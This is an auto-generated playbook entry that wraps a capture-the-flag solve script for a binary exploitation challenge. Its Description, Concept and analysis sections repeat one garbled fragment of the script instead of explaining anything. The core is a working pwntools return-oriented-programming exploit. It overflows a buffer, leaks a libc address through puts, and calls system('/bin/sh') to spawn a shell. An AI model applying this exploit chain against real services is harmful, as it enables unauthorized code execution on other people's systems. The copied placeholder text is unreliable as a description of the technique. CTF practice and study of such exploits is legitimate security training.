# challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5428BFBA6EDF4881`
> Repository: PWrWhiteHats/BtS-2026-Writeups
> Original path: pwn/shellcode2/challenge/solve.py
> Source: https://github.com/PWrWhiteHats/BtS-2026-Writeups/blob/64019cc2850bad31610780ce87689b74d3dc3977/pwn/shellcode2/challenge/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python3 exe = ELF("./a.out") #gdb.attach(io)

## Concept

!/usr/bin/env python3 exe = ELF("./a.out") #gdb.attach(io)

## Objective

Use the documented challenge script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- challenge
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 exe = ELF("./a.out") #gdb.attach(io)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: challenge

Run the documented challenge script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF("./a.out_patched")
# exe = ELF("./a.out")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe
context.terminal = "alacritty -e".split()

def conn():
    if args.REMOTE:
        io = remote("0", 1337)
    else:
        if args.GDB:
            io = gdb.debug([exe.path], aslr=False, api=False, gdbscript="""
            set follow-fork-mode parent
            """)
        else:
            io = process([exe.path])
            #gdb.attach(io)
    return io

def main():
    io = conn()
    pop_rdi = ROP(exe).find_gadget(['pop rdi', 'ret'])[0]
    ret = ROP(exe).find_gadget(['ret'])[0]
    payload = b"0<<\x59" + b"3" * 10
    payload = payload + cyclic(138)
    payload += p64(pop_rdi) + p64(0x404000)
    payload += p64(0x401030) # plt puts
    payload += p64(0x0000000000401460) # main
    payload += b"\x02"
    io.send(payload)
    io.recvuntil(b"gave me: ")
    io.recvline()
    puts_leak = u64(io.recv(6).ljust(8, b"\x00"))
    info(f'{puts_leak = :#x}')

    payload = b"0<<\x59" + b"3" * 10
    payload = payload + cyclic(138)
    payload += p64(0x61616161) * 100
    io.send(payload)

    io.recvuntil(b"gave me: ")

    payload = b"0<<\x59" + b"3" * 10
    payload = payload + cyclic(138)
    libc.address = puts_leak-0x8eb40
    binsh = next(libc.search(b"/bin/sh"))
    payload += p64(pop_rdi) + p64(binsh) + p64(libc.sym['system'])
    io.send(payload)

    io.interactive()

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `PWrWhiteHats/BtS-2026-Writeups`
- Path: `pwn/shellcode2/challenge/solve.py`
- Commit: `64019cc2850bad31610780ce87689b74d3dc3977`
- URL: https://github.com/PWrWhiteHats/BtS-2026-Writeups/blob/64019cc2850bad31610780ce87689b74d3dc3977/pwn/shellcode2/challenge/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
